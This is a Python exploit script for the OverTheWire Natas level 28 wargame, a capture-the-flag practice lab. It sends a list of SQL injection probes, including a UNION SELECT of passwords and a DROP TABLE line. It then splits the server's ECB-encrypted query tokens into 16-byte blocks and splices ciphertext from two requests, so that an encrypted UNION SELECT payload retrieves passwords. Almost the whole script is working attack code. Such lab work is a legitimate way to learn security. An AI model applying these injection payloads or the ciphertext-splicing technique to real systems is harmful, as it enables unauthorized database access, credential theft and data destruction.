import requests
from urllib.parse import urlparse, parse_qs
import base64

URL = "http://natas28.natas.labs.overthewire.org"
AUTH = ("natas28", "<password>")

queries = [
    # Length probing
    "",
    "a",
    "aa",
    "aaa",
    "aaaa",
    "aaaaa",
    "aaaaaa",
    "aaaaaaa",
    "aaaaaaaa",
    "aaaaaaaaa",
    "aaaaaaaaaa",
    "aaaaaaaaaaa",
    "aaaaaaaaaaaa",
    "aaaaaaaaaaaaa",
    "aaaaaaaaaaaaaa",
    "aaaaaaaaaaaaaaa",
    "aaaaaaaaaaaaaaaa",
    "aaaaaaaaaaaaaaaaa",
    # Pattern detection
    "b",
    "bb",
    "bbbbbbbbbbbbbbbb",
    "test",
    "test",
    "A",
    "AAAAAAAAAAAAAAAA",
    # SQL injection probes
    "'",
    "''",
    "' OR 1=1 --",
    "' OR '1'='1",
    "' UNION SELECT 1 --",
    "' UNION SELECT password FROM users --",
    "' UNION ALL SELECT 1,2,3 --",
    "1' ORDER BY 1 --",
    "1' ORDER BY 10 --",
    "\" OR 1=1 --",
    "1; DROP TABLE jokes --",
    "' AND 1=1 --",
    "' AND 1=0 --",
]

def test_query(q):
    response = requests.post(url=URL, auth=AUTH, data={"query": q})
    with open("results.txt", 'a') as f:
        encoded = parse_qs(urlparse(response.url).query)["query"][0]
        raw_bytes = base64.b64decode(encoded)
        f.write(f"{q:<45} ({len(raw_bytes)} bytes) -> (Full query): {encoded}\n")




def get_encrypted_bytes(q):
    response = requests.post(url=URL, auth=AUTH, data={"query": q}) 
    encoded = parse_qs(urlparse(response.url).query)["query"][0]
    return base64.b64decode(encoded)

def split_into_blocks(cipher):
    # split into 16-byte blocks
    blocks = [cipher[i:i+16] for i in range(0, len(cipher), 16)]
    for i, b in enumerate(blocks):
        print(f"Block {i}: {b.hex()}")
    return blocks

# for i in range(0, 16):
#     print(f"Block with {i} extra char")
#     split_into_blocks(get_encrypted_bytes("a" * i))

q1 = get_encrypted_bytes("a" * 8)
q2 = get_encrypted_bytes("a" * 10 + " UNION ALL SELECT password FROM users -- ")

spliced = q1[:48] + q2[48:]
payload = base64.b64encode(spliced).decode()

response = requests.get(URL + "/search.php/", auth=AUTH, params={"query": payload})
print(response.text)
